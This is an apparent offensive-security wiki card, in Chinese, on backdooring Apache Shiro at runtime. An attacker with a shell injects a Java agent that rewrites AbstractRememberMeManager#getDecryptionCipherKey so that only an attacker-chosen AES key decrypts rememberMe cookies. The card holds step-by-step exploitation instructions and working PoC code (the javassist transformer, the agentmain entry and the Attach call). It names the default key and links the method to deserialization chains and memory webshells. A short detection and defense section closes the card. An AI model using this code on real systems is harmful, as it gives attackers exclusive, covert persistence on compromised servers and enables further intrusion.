---
id: web-java-framework-shiro-agent-hook-getdecryptioncipherkey-replace-key
title: Java Agent 改写 AbstractRememberMeManager#getDecryptionCipherKey：运行期替换 Shiro rememberMe 密钥
type: scenario
domain: web
path: web/java/framework/shiro
technique: java-agent-hook-shiro-getdecryptioncipherkey-key-replace
tags:
- java
- shiro
- rememberme
- cipherkey
- java-agent
- javassist
- instrumentation
- attach-api
- persistence
- post-exploitation
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V915
  verified_at: '2026-11-17T17:34:58+08:00'
  notes: 已对照原文与图片15/16/17核对：改写AbstractRememberMeManager#getDecryptionCipherKey(insertBefore setCipherKey/setBody返回固定key)、注入前后shiro_tool扫描key由kPH+bIxk5D2deZiIxcaaaA==变为4AvVhmFLUs0KTA3Kprsdag==与原文截图一致；原文代码块沿用ApplicationFilterChain常量属原文笔误，卡内PoC已正确指向AbstractRememberMeManager。setCipherKey为1.2.x API、新版setEncryption/DecryptionCipherKey的版本差异说明合理。dedup_review成立：与runtime-reflect卡(应用内反射filterConfigs)入口与实现不同，非同一条链。未验证点：未实机注入
url: /docs/web/java/framework/shiro/web-java-framework-shiro-agent-hook-getdecryptioncipherkey-replace-key/
draft: false
kb_aliases:
- Agent 改 Shiro key
- getDecryptionCipherKey 字节码改写
- setCipherKey 后门
- rememberMe 密钥替换
- Shiro 密钥独占
---

## 一句话结论

在已取得目标主机与 JVM 同 UID 的 Shell 后，可用 Attach API 注入 agent，用 javassist 改写 `org.apache.shiro.mgt.AbstractRememberMeManager#getDecryptionCipherKey`：`insertBefore` 中调用 `$0.setCipherKey(<攻击者密钥>)` 或 `setBody` 直接 `return` 固定密钥，使 Shiro 此后只用攻击者掌握的 AES key 解密 rememberMe Cookie——旧默认/泄露 key 全部失效，其他攻击者的反序列化载荷不再生效，而攻击者可继续用新 key 伪造身份或投递利用链，形成进程存活期内的独占后门。

## 原理

- **rememberMe 的解密路径**：Shiro 处理 `rememberMe` Cookie 时先 Base64 解码，再由 `AbstractRememberMeManager` 持有的 `CipherService` 做 AES 解密，密钥来自 `getDecryptionCipherKey()`（加密方向对应 `getEncryptionCipherKey()`）。解密成功后再反序列化得到 principal——这正是 Shiro-550 类漏洞的入口。
- **为什么改 getter 就成立**：`getDecryptionCipherKey()` 每次解密都会被调用，返回值就是实际使用的 key。通过 `Instrumentation.retransformClasses()` 在方法入口插入 `$0.setCipherKey(newKey)`（`$0` 为方法所属 `AbstractRememberMeManager` 实例），可在原方法读取字段前把 encryption/decryption 两个字段同时改写，随后原逻辑返回新值；也可用 `setBody` 让方法直接返回攻击者常量。字节码层改写不依赖找到 `SecurityManager` 对象或 `filterConfigs`，只要类已加载且可重转换即可。
- **攻击效果与动机**：旧 key（如 Shiro 默认 `kPH+bIxk5D2deZiIxcaaaA==`）一旦众所周知，任何攻击者都能打这个点；把 key 换成只有自己知道的值，等价于「独占」该漏洞——别人的 rememberMe 载荷全部解密失败，攻击者却随时能用新 key 继续打通。对防守方而言表现为「默认 key 突然失效、key 扫描工具报出陌生 key」。
- **双向密钥要同时改**：服务器解密 Cookie 用 decryption key、签发 Cookie 用 encryption key。只改 decryption key 时攻击者伪造的载荷可用，但服务器自己签发的 rememberMe 会失效（管理员勾选「记住我」后掉登录）；用 `setCipherKey`（Shiro 1.2.x 的 API）会把两者一起设置，最省事。
- **版本差异**：Shiro 1.2.x 的 `AbstractRememberMeManager` 提供 `setCipherKey(byte[])`；较新版本拆为 `setEncryptionCipherKey`/`setDecryptionCipherKey`，此时在 `insertBefore` 里分别调用两个 setter，或直接 `setBody` 返回固定 key。AES-CBC 下 key 必须为 16 字节；Shiro 1.7+ 的 GCM 模式（`AesCipherService` 配置为 AES/GCM）同样用 16 字节 key，但密文格式不同，伪造侧需相应调整。
- **为什么是「后门」而非「修复」**：改动只在内存中、随进程重启失效；配置文件里的 key 仍然是旧的，管理员重置配置或轮换默认 key 都不会消除攻击者的新 key，必须重启进程才能恢复。

## 触发条件

- 已获得目标主机 Shell 或代码执行，且与目标 JVM 同 UID（或 root）；Attach 未被 `-XX:+DisableAttachMechanism` 禁用。
- 目标为使用 rememberMe 的 Shiro 应用（`CookieRememberMeManager`），`AbstractRememberMeManager` 已加载且 `isModifiableClass` 为真。
- agent jar（含 javassist）在目标机可读路径上；无 RASP 拦截 `addTransformer`/`retransformClasses`。
- 攻击者事先确定要使用的 16 字节 AES key（Base64 编码后放入载荷）。

## 利用步骤

1. 确认目标 Shiro 应用与 JVM：`jps -l` / `ps -ef | grep -i bootstrap` 取 PID；确认站点存在 rememberMe（登录勾选「记住我」）。
2. 编写 Agent：`agentmain` 中注册 `ClassFileTransformer`（canRetransform=true），遍历 `getAllLoadedClasses()` 命中 `org.apache.shiro.mgt.AbstractRememberMeManager` 后 `retransformClasses`。
3. Transformer 中 javassist 取 `getDecryptionCipherKey` 方法：旧版本 `insertBefore("$0.setCipherKey(org.apache.shiro.codec.Base64.decode(\"<新key>\"));")`；新版本改为分别调用 `setEncryptionCipherKey`/`setDecryptionCipherKey`，或 `setBody("{ return org.apache.shiro.codec.Base64.decode(\"<新key>\"); }")`。
4. `MANIFEST.MF` 声明 `Agent-Class`、`Can-Redefine-Classes: true`、`Can-Retransform-Classes: true`，打包 agent jar。
5. 用 Attacher（`VirtualMachine.attach(pid).loadAgent(jar)`）注入；用 key 扫描工具（shiro_tool 类）对目标做 rememberMe 检测，确认报出的 key 已变为攻击者设定的值。
6. 用新 key 按 Shiro-550 格式构造 rememberMe 载荷，验证旧 key 载荷失效、新 key 载荷可打；记录该 key 作为后续入口。
7. 需要恢复时重启进程（运行期改回仅对当前进程有效，config 中的原 key 未变）。

## PoC

Transformer 核心（旧版 Shiro，1.2.x）：

```java
public class ShiroKeyTransformer implements ClassFileTransformer {
    public byte[] transform(ClassLoader loader, String className, Class<?> redef,
                            java.security.ProtectionDomain pd, byte[] buf) {
        if (!"org.apache.shiro.mgt.AbstractRememberMeManager".equals(className.replace('/', '.')))
            return null;
        try {
            ClassPool cp = ClassPool.getDefault();
            if (redef != null) cp.insertClassPath(new ClassClassPath(redef));
            CtClass cc = cp.get("org.apache.shiro.mgt.AbstractRememberMeManager");
            CtMethod m = cc.getDeclaredMethod("getDecryptionCipherKey");
            // 每次取解密 key 前，把加密/解密 key 一起替换为攻击者 key
            m.insertBefore("$0.setCipherKey(org.apache.shiro.codec.Base64.decode(\"<16字节key的base64>\"));");
            byte[] out = cc.toBytecode();
            cc.detach();
            return out;
        } catch (Exception e) { e.printStackTrace(); return null; }
    }
}
```

Agent 入口与 Attacher：

```java
public class KeyAgent {
    public static void agentmain(String args, Instrumentation inst) throws Exception {
        inst.addTransformer(new ShiroKeyTransformer(), true);
        for (Class<?> c : inst.getAllLoadedClasses())
            if (c.getName().equals("org.apache.shiro.mgt.AbstractRememberMeManager"))
                inst.retransformClasses(c);
    }
}
// Attacher：VirtualMachine.attach(pid).loadAgent("shiroKey.jar").detach();
```

新版本（无 `setCipherKey`）改用：

```java
m.insertBefore("$0.setEncryptionCipherKey(org.apache.shiro.codec.Base64.decode(\"<key>\"));" +
               "$0.setDecryptionCipherKey(org.apache.shiro.codec.Base64.decode(\"<key>\"));");
// 或 m.setBody("{ return org.apache.shiro.codec.Base64.decode(\"<key>\"); }");
```

验证：对目标运行密钥检测工具，注入前报默认 key（如 `kPH+bIxk5D2deZiIxcaaaA==`），注入后报攻击者设定的 key（如 `4AvVhmFLUs0KTA3Kprsdag==`）。

## 变体与关联

- 机制对比：[[web-java-framework-shiro-runtime-reflect-replace-rememberme-cipherkey]] 走「已控代码 → 线程 classloader → StandardContext.filterConfigs → rememberMeManager 反射 setter」；本卡走「外部 Attach → 字节码改写 getter」，不需要定位运行中的 Shiro Filter 对象，也不需要先有应用内代码执行，只要有主机 Shell 即可。
- 关联（同一注入通道）：[[web-java-classloader-agentmain-javassist-filterchain-password-cmd-memshell]]（同一 Attach+agentmain+javassist 框架，改为注入 doFilter 命令马）；[[web-java-classloader-deser-attach-agent-filterchain-memshell]]（反序列化链驱动 Attach 的变体）。
- 利用衔接：改 key 后可继续用新 key 投递 CommonsBeanutils1/TemplatesImpl 等链或内存马，[[web-java-framework-shiro-550-hardcoded-key-deserialization]] 的载荷只需换用新 key 重新加密。
- 变体：只改 `getEncryptionCipherKey`（影响服务器签发侧，使管理员 rememberMe 全部失效）；改 `getCipherKey` 或 CipherService 的加解密方法；配合删 Cookie/改 Session 逻辑做定向拒绝。
- 边界：进程重启即恢复；若应用启动时从 KMS/环境变量动态注入 key 且每次轮换，攻击者改的 key 仍只在本进程有效；强封装/RASP 阻断 retransform 时失败；改 key 会让旧 rememberMe 会话全部失效，隐蔽性差、易被管理员发现。

## 检测与防御

- 检测：对 `AbstractRememberMeManager` 类做字节码基线比对（Arthas `jad`、`jcmd GC.class_stats`）；RASP 监控 `Instrumentation#addTransformer`/`retransformClasses` 与非白名单类的重转换；rememberMe key 扫描结果突然从已知 key 变为陌生 key，且站点默认 key 载荷失效。
- 检测（主机）：`/tmp/.attach_pid*`、`.java_pid*`；`Attach Listener` 线程；异常 `loadAgent` 与 agent jar 落地。
- 防御：`-XX:+DisableAttachMechanism`；限制 Web 进程账户权限；rememberMe 密钥托管到不可变配置并监控运行期变化；部署 RASP 保护 Shiro 关键类；升级 Shiro 并禁用不必要的 rememberMe（`setRememberMeManager(null)` 或改用无状态鉴权）。
- 应急：发现 key 被改后必须重启进程并排查入侵入口；仅修改配置文件/轮换默认 key 不会覆盖内存中的攻击者 key。
